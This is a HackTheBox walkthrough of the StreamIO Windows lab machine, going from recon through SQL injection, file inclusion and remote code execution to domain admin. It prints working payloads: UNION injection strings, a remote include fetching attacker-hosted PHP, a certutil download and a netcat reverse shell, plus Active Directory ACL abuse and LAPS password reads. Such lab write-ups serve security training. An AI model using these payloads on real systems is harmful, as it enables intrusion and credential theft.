---
description: >-
  StreamIO HackTheBox Medium Windows writeup covering AD enumeration, SQL
  injection, LFI, RCE, MSSQL pivoting, credential recovery, ACL abuse, and LAPS.
icon: microsoft
---

# StreamIO

{% embed url="https://app.hackthebox.com/machines/StreamIO" %}

{% hint style="warning" %}
**Skills**

* Active Directory enumeration and Kerberos username discovery
* UNION-based SQL injection and MD5 hash cracking
* Local file inclusion, remote code execution, and MSSQL pivoting
* Firefox credential recovery, Active Directory ACL abuse, and LAPS password retrieval
{% endhint %}

### Reconnaissance

#### Prepare the workspace

Create a workspace for reconnaissance data, content, exploits, and scripts. Then verify connectivity to the target.

```bash
mkt () {
	mkdir -p nmap content exploits scripts
}

mkt

ping -c 1 10.129.11.121
```

<figure><img src="../../.gitbook/assets/image (2204).png" alt=""><figcaption></figcaption></figure>

#### Discover open ports

Run a full TCP scan and save the results.

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.11.121 -oG allPorts
```

The scan identifies the following open ports:

> 53,80,88,135,139,389,443,445,464,593,636,3268,3269,5985,9389,49667,49677,49678,49709

<figure><img src="../../.gitbook/assets/image (2205).png" alt=""><figcaption></figcaption></figure>

#### Identify services and versions

Scan the discovered ports to identify services and versions.

```bash
nmap -sCV -p53,80,88,135,139,389,443,445,464,593,636,3268,3269,5985,9389,49667,49677,49678,49709 10.129.11.121 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (2206).png" alt=""><figcaption></figcaption></figure>

The scan identifies the `streamIO.htb` domain and the `watch.streamIO.htb` subdomain. Add both entries to `/etc/hosts`.

```bash
echo '10.129.11.121 streamIO.htb watch.streamIO.htb' >> /etc/hosts 
```

#### Enumerate Kerberos usernames

Use Kerbrute to enumerate valid domain accounts.

```bash
kerbrute userenum --domain "streamIO.htb" --dc 10.129.11.121 /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

This identifies:

* martin
* administrator

<figure><img src="../../.gitbook/assets/image (2207).png" alt=""><figcaption></figcaption></figure>

The primary site exposes four additional usernames:

```bash
barry
oliver
samantha
Johan
```

<figure><img src="../../.gitbook/assets/image (2212).png" alt=""><figcaption></figcaption></figure>

The application also allows user registration.

<figure><img src="../../.gitbook/assets/image (2211).png" alt=""><figcaption></figcaption></figure>

#### Inspect web content

Directory enumeration reveals an `/admin` directory.

<figure><img src="../../.gitbook/assets/image (2213).png" alt=""><figcaption></figcaption></figure>

Direct access to `/admin` returns a forbidden response.

<figure><img src="../../.gitbook/assets/image (2214).png" alt=""><figcaption></figcaption></figure>

Enumerate PHP files within the protected directory.

```bash
gobuster dir -w `fzf-wordlists` -u https://streamio.htb/admin/ -x php -t 100 -k
```

This reveals `master.php`, which returns `Only accessable through includes`.

<figure><img src="../../.gitbook/assets/image (2215).png" alt=""><figcaption></figcaption></figure>

The HTTPS service also exposes the PHP-based `watch.streamio.htb` subdomain.

<figure><img src="../../.gitbook/assets/image (2209).png" alt=""><figcaption></figcaption></figure>

Enumerate its content.

```bash
gobuster dir -w `fzf-wordlists` -u https://watch.streamio.htb/ -x php,aspx,asp -t 100 -k
```

The following resources are available:

* search.php
* index.php
* blocked.php
* static

### SQL injection discovery

The search field blocks a basic SQL injection payload:

```bash
q=' or 1=1-- 
```

<figure><img src="../../.gitbook/assets/image (2210).png" alt=""><figcaption></figcaption></figure>

However, the following payload produces a significantly larger response. This confirms an injectable parameter.

```bash
q=' AND 1=1-- -
```

### UNION-based SQL injection

A `UNION SELECT` payload confirms that six columns are available.

```bash
q=test ' union select 1,2,3,4,5,6-- -
```

<figure><img src="../../.gitbook/assets/image (2216).png" alt=""><figcaption></figcaption></figure>

Enumerate the database tables.

```bash
q=test ' union select 1,table_name,3,4,5,6 from information_schema.tables-- -
```

The output includes the `movies` and `users` tables.

<figure><img src="../../.gitbook/assets/image (2217).png" alt=""><figcaption></figcaption></figure>

Enumerate the `users` table columns.

{% code overflow="wrap" %}
```bash
test ' union select 1,column_name,3,4,5,6 from information_schema.columns where table_name='users'-- -
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2218).png" alt=""><figcaption></figcaption></figure>

Extract the `username` and `password` columns.

{% code overflow="wrap" %}
```bash
q=test ' union select 1,CONCAT(username, ':', password),3,4,5,6 from users-- -
```
{% endcode %}

> admin:21232f297a57a5a743894a0e4a801fc3\
> admin:665a50ac9eaa781e4f7f04199db97a11\
> Alexendra:1c2b3d8270321140e5153f6637d3ee53\
> Austin:0049ac57646627b8d7aeaccf8b6a936f\
> Barbra:3961548825e3e21df5646cafe11c6c76\
> Barry:54c88b2dbd7b1a84012fabc1a4c73415\
> Baxter:22ee218331afd081b0dcd8115284bae3\
> Bruno:2a4e2cf22dd8fcb45adcb91be1e22ae8\
> Carmon:35394484d89fcfdb3c5e447fe749d213\
> Clara:ef8f3d30a856cf166fb8215aca93e9ff\
> Diablo:ec33265e5fc8c2f1b0c137bb7b3632b5\
> Garfield:8097cedd612cc37c29db152b6e9edbd3\
> Gloria:0cfaaaafb559f081df2befbe66686de0\
> James:c660060492d9edcaa8332d89c99c9239\
> jordan:d260f305c592cba248a56bbb1bf6444f\
> Juliette:6dcd87740abb64edfa36d170f0d5450d\
> Lauren:08344b85b329d7efd611b7a7743e8a09\
> Lenord:ee0b8a0937abd60c2882eacb2f8dc49f\
> Lucifer:7df45a9e3de3863807c026ba48e55fb3\
> Michelle:b83439b16f844bd6ffe35c02fe21b3c0\
> Oliver:fd78db29173a5cf701bd69027cb9bf6b\
> Robert:f03b910e2bd0313a23fdd7575f34a694\
> Robin:dc332fb5576e9631c9dae83f194f8e70\
> Sabrina:f87d3c0d6c8fd686aacc6627f1f493a5\
> Samantha:083ffae904143c4796e464dac33c1f7d\
> Stan:384463526d288edcc95fc3701e523bc7\
> Thane:3577c47eb1e12c8ba021611e1280753c\
> Theodore:925e5408ecb67aea449373d668b7359e\
> Victor:bf55e15b119860a6e6b5a164377da719\
> Victoria:b22abb47a02b52d5dfa27fb0b534f693\
> William:d62be0dc82071bccc1322d64ec5b6c51\
> yoshihide:b779ba15cedfd22a023c4d8bcf5f2332

<figure><img src="../../.gitbook/assets/image (2219).png" alt=""><figcaption></figcaption></figure>

### Crack recovered hashes

Use John the Ripper with the `rockyou.txt` wordlist.

{% code overflow="wrap" %}
```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```
{% endcode %}

The following passwords are recovered:

> highschoolmusical (?)\
> admin (?)\
> physics69i (?)\
> paddpadd (?)\
> 66boysandgirls.. (?)\
> %$clara (?)\
> $monique$1991$ (?)\
> $hadoW (?)\
> $3xybitch (?)\
> \##123a8j8w5123## (?)\
> !?Love?!123 (?)\
> !5psycho8! (?)\
> !!sabrina$

<figure><img src="../../.gitbook/assets/image (2220).png" alt=""><figcaption></figcaption></figure>

Credential testing identifies a successful login, indicated by an HTTP `302 Found` response:

* `yoshihide` / `66boysandgirls..`

<figure><img src="../../.gitbook/assets/image (2221).png" alt=""><figcaption></figcaption></figure>

These credentials provide access to the administration panel.

<figure><img src="../../.gitbook/assets/image (2222).png" alt=""><figcaption></figcaption></figure>

### Parameter discovery

Fuzz the authenticated administration page for hidden parameters.

{% code overflow="wrap" %}
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u "https://streamio.htb/admin/index.php?FUZZ=1" -H "Cookie: PHPSESSID=laaliim7k3sqd771le4ijulce9" -fs 1678
```
{% endcode %}

This reveals the `debug` parameter.

<figure><img src="../../.gitbook/assets/image (2223).png" alt=""><figcaption></figcaption></figure>

### Local file inclusion

The `debug` parameter accepts PHP wrappers and can read local files.

{% code overflow="wrap" %}
```bash
php://filter/convert.base64-encode/resource=C:/Windows/System32/drivers/etc/hosts
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2224).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2225).png" alt=""><figcaption></figcaption></figure>

Reading `index.php` reveals database credentials:

<figure><img src="../../.gitbook/assets/image (2226).png" alt=""><figcaption></figcaption></figure>

* db\_admin
* B1@hx31234567890

Retrieve the `master.php` source code.

{% code overflow="wrap" %}
```bash
?debug=php://filter/convert.base64-encode/resource=master.php
```
{% endcode %}

The decoded source contains the following logic:

{% code overflow="wrap" %}
```php
�yr<h1>Movie managment</h1>
<?php
if(!defined('included'))
        die("Only accessable through includes");
if(isset($_POST['movie_id']))
{
$query = "delete from movies where id = ".$_POST['movie_id'];
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
}
$query = "select * from movies order by movie";
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
while($row = sqlsrv_fetch_array($res, SQLSRV_FETCH_ASSOC))
{
?>

<div>
        <div class="form-control" style="height: 3rem;">
                <h4 style="float:left;"><?php echo $row['movie']; ?></h4>
                <div style="float:right;padding-right: 25px;">
                        <form method="POST" action="?movie=">
                                <input type="hidden" name="movie_id" value="<?php echo $row['id']; ?>">
                                <input type="submit" class="btn btn-sm btn-primary" value="Delete">
                        </form>
                </div>
        </div>
</div>
<?php
} # while end
?>
<br><hr><br>
<h1>Staff managment</h1>
<?php
if(!defined('included'))
        die("Only accessable through includes");
$query = "select * from users where is_staff = 1 ";
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
if(isset($_POST['staff_id']))
{
?>
<div class="alert alert-success"> Message sent to administrator</div>
<?php
}
$query = "select * from users where is_staff = 1";
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
while($row = sqlsrv_fetch_array($res, SQLSRV_FETCH_ASSOC))
{
?>

<div>
        <div class="form-control" style="height: 3rem;">
                <h4 style="float:left;"><?php echo $row['username']; ?></h4>
                <div style="float:right;padding-right: 25px;">
                        <form method="POST">
                                <input type="hidden" name="staff_id" value="<?php echo $row['id']; ?>">
                                <input type="submit" class="btn btn-sm btn-primary" value="Delete">
                        </form>
                </div>
        </div>
</div>
<?php
} # while end
?>
<br><hr><br>
<h1>User managment</h1>
<?php
if(!defined('included'))
        die("Only accessable through includes");
if(isset($_POST['user_id']))
{
$query = "delete from users where is_staff = 0 and id = ".$_POST['user_id'];
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
}
$query = "select * from users where is_staff = 0";
$res = sqlsrv_query($handle, $query, array(), array("Scrollable"=>"buffered"));
while($row = sqlsrv_fetch_array($res, SQLSRV_FETCH_ASSOC))
{
?>

<div>
        <div class="form-control" style="height: 3rem;">
                <h4 style="float:left;"><?php echo $row['username']; ?></h4>
                <div style="float:right;padding-right: 25px;">
                        <form method="POST">
                                <input type="hidden" name="user_id" value="<?php echo $row['id']; ?>">
                                <input type="submit" class="btn btn-sm btn-primary" value="Delete">
                        </form>
                </div>
        </div>
</div>
<?php
} # while end
?>
<br><hr><br>
<form method="POST">
<input name="include" hidden>
</form>
<?php
if(isset($_POST['include']))
{
if($_POST['include'] !== "index.php" ) 
eval(file_get_contents($_POST['include']));
else
echo(" ---- ERROR ---- ");
}
?>
```
{% endcode %}

The source evaluates the contents of a user-controlled `include` value:

{% code overflow="wrap" %}
```bash
eval(file_get_contents($_POST['include']));
```
{% endcode %}

This enables remote code execution when the supplied file is reachable from the target. Send a POST request that loads a test file from the attacker-controlled web server.

{% code overflow="wrap" %}
```bash
POST /admin/index.php?debug=master.php HTTP/2
Host: streamio.htb
Cookie: PHPSESSID=laaliim7k3sqd771le4ijulce9
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:159.0) Gecko/20100101 Firefox/159.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 33

include=http://10.10.15.2/testing
```
{% endcode %}

The web server receives the request.

<figure><img src="../../.gitbook/assets/image (2228).png" alt=""><figcaption></figcaption></figure>

Create a PHP file that runs `ipconfig` to confirm command execution.

{% code overflow="wrap" %}
```php
system("ipconfig");
```
{% endcode %}

Load the file through the `include` parameter:

{% code overflow="wrap" %}
```bash
include=http://10.10.15.2/cmd.php
```
{% endcode %}

The response displays the `ipconfig` output, confirming remote code execution.

<figure><img src="../../.gitbook/assets/image (2229).png" alt=""><figcaption></figcaption></figure>

### Initial access and MSSQL pivot

Upload `nc.exe` to obtain a reverse shell.

{% code overflow="wrap" %}
```bash
cp /usr/share/seclists/Web-Shells/FuzzDB/nc.exe .
```
{% endcode %}

Use a writable directory, such as:

```bash
C:\Windows\System32\spool\drivers\color
```

{% embed url="https://github.com/api0cradle/UltimateAppLockerByPassList/blob/master/Generic-AppLockerbypasses.md" %}

{% code overflow="wrap" %}
```bash
system("certutil.exe -urlcache -split -f \"http://10.10.15.2:8000/nc.exe\" \"C:\\Windows\\System32\\spool\\drivers\\color\\nc.exe\"");
```
{% endcode %}

Start a web server to host the binary.

{% code overflow="wrap" %}
```bash
python3 -m http.server 8000
```
{% endcode %}

The PHP payload downloads `nc.exe` to the writable directory.

<figure><img src="../../.gitbook/assets/image (2231).png" alt=""><figcaption></figcaption></figure>

Create a second payload that starts a reverse shell.

{% code overflow="wrap" %}
```bash
system("C:\\Windows\\System32\\spool\\drivers\\color\\nc.exe -e cmd.exe 10.10.15.2 4444");
```
{% endcode %}

Start a listener:

{% code overflow="wrap" %}
```bash
nc -nvlp 4444
```
{% endcode %}

Loading the payload returns a shell on the target.

<figure><img src="../../.gitbook/assets/image (2236).png" alt=""><figcaption></figcaption></figure>

Pivot the local MSSQL service through Chisel.

{% code overflow="wrap" %}
```bash
chisel server --port 9999 --reverse
```
{% endcode %}

{% code overflow="wrap" %}
```bash
.\chisel.exe client http://10.10.15.2:9999 R:11433:127.0.0.1:1433
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2237).png" alt=""><figcaption></figcaption></figure>

Connect to the forwarded MSSQL port with the recovered database credentials.

{% code overflow="wrap" %}
```bash
mssqlclient.py db_admin@127.0.0.1 -p 11433
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2243).png" alt=""><figcaption></figcaption></figure>

List the databases. The output includes `streamio_backup`.

{% code overflow="wrap" %}
```bash
SELECT name FROM sys.databases;
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2245).png" alt=""><figcaption></figcaption></figure>

Select the backup database:

{% code overflow="wrap" %}
```bash
use streamio_backup;
```
{% endcode %}

Enumerate its tables:

{% code overflow="wrap" %}
```bash
SELECT TABLE_SCHEMA, TABLE_NAME FROM INFORMATION_SCHEMA.TABLES;
```
{% endcode %}

Query the users table to retrieve the stored hashes:

> nikk37:389d14cb8e4e9b94b137deb1caf0612a\
> yoshihide:b779ba15cedfd22a023c4d8bcf5f2332\
> James:c660060492d9edcaa8332d89c99c9239\
> Theodore:925e5408ecb67aea449373d668b7359e\
> Samantha:083ffae904143c4796e464dac33c1f7d\
> Lauren:08344b85b329d7efd611b7a7743e8a09\
> William:d62be0dc82071bccc1322d64ec5b6c51\
> Sabrina:f87d3c0d6c8fd686aacc6627f1f493a5

<figure><img src="../../.gitbook/assets/image (2253).png" alt=""><figcaption></figcaption></figure>

Crack the hashes with John the Ripper.

{% code overflow="wrap" %}
```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2259).png" alt=""><figcaption></figcaption></figure>

The `nikk37` hash resolves to `get_dem_girls2@yahoo.com`.

The user profile exists on the target.

<figure><img src="../../.gitbook/assets/image (2264).png" alt=""><figcaption></figcaption></figure>

Validate the credentials, then connect over WinRM as `nikk37` to retrieve `user.txt`.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.11.144 -u 'nikk37' -p 'get_dem_girls2@yahoo.com'
nxc winrm 10.129.11.144 -u 'nikk37' -p 'get_dem_girls2@yahoo.com'
evil-winrm -i 10.129.11.144 -u 'nikk37' -p 'get_dem_girls2@yahoo.com'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2266).png" alt=""><figcaption></figcaption></figure>

### Credential recovery

Run WinPEAS to identify Firefox credential files. Firefox stores encrypted logins in `logins.json` and its decryption key in `key4.db`.

{% code overflow="wrap" %}
```
Firefox credentials file exists at C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\br53rxeg.default-release\key4.db
    Firefox credentials file exists at C:\Users\nikk37\AppData\Roaming\Mozilla\Firefox\Profiles\br53rxeg.default-release\logins.json
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2269).png" alt=""><figcaption></figcaption></figure>

Use Firepwd to decrypt the recovered Firefox profile.

{% embed url="https://github.com/lclevy/firepwd" %}

Download the profile directory and run:

{% code overflow="wrap" %}
```bash
python3 firepwd.py -d /workspace/exploits/decrypt/Profiles/br53rxeg.default-release/
```
{% endcode %}

The decrypted credentials provide access to `slack.streamio.htb`:

> admin:JDg0dd1s@d0p3cr3@t0r\
> nikk37:n1kk1sd0p3t00:)\
> yoshihide:paddpadd@12\
> JDgodd:password@12

<figure><img src="../../.gitbook/assets/image (2270).png" alt=""><figcaption></figcaption></figure>

Test the recovered credentials against domain accounts.

{% code overflow="wrap" %}
```bash
nxc smb 10.129.11.144 -u users_dc -p passwords_v2 --continue-on-success
```
{% endcode %}

The password belongs to `JDgodd`:

* JDgodd
* JDg0dd1s@d0p3cr3@t0r

<figure><img src="../../.gitbook/assets/image (2271).png" alt=""><figcaption></figcaption></figure>

### Active Directory privilege escalation

Collect Active Directory relationship data with BloodHound.

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'JDgodd' -p 'JDg0dd1s@d0p3cr3@t0r' -d streamio.htb -dc streamio.htb -ns 10.129.11.144 -c All --zip
```
{% endcode %}

BloodHound shows that `JDgodd` has `WriteOwner` rights over the `CORE STAFF` group.

<figure><img src="../../.gitbook/assets/image (2272).png" alt=""><figcaption></figcaption></figure>

Take ownership of the group.

{% code overflow="wrap" %}
```bash
owneredit.py -action write -new-owner 'JDgodd' -target 'CORE STAFF' 'streamio.htb'/'JDgodd':'JDg0dd1s@d0p3cr3@t0r'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2279).png" alt=""><figcaption></figcaption></figure>

Grant `JDgodd` full control over the group. This allows the account to add members.

{% code overflow="wrap" %}
```bash
dacledit.py -action write -principal 'JDgodd' -rights FullControl -target 'CORE STAFF' 'streamio.htb'/'JDgodd':'JDg0dd1s@d0p3cr3@t0r'
```
{% endcode %}

Add `JDgodd` to `CORE STAFF`.

{% code overflow="wrap" %}
```bash
net rpc group addmem "CORE STAFF" "JDgodd" -U "streamio.htb"/"JDgodd"%"JDg0dd1s@d0p3cr3@t0r" -S "10.129.11.144" 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2285).png" alt=""><figcaption></figcaption></figure>

Confirm the updated group membership.

{% code overflow="wrap" %}
```bash
net user JDgodd
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2286).png" alt=""><figcaption></figcaption></figure>

`CORE STAFF` can read the LAPS password.

<figure><img src="../../.gitbook/assets/image (2287).png" alt=""><figcaption></figcaption></figure>

Retrieve the password with `pyLAPS`.

{% embed url="https://www.thehacker.recipes/ad/movement/dacl/readlapspassword" %}

{% code overflow="wrap" %}
```bash
pyLAPS.py --action get -d "streamio.htb" -u "JDgodd" -p "JDg0dd1s@d0p3cr3@t0r" --dc-ip "10.129.11.144"
```
{% endcode %}

The command recovers the Administrator password:

> `NR/v27+3&8h8w[`

<figure><img src="../../.gitbook/assets/image (2288).png" alt=""><figcaption></figcaption></figure>

Connect as `Administrator` over WinRM to retrieve `root.txt`.

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.11.144 -u Administrator -p 'NR/v27+3&8h8w['
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2289).png" alt=""><figcaption></figcaption></figure>
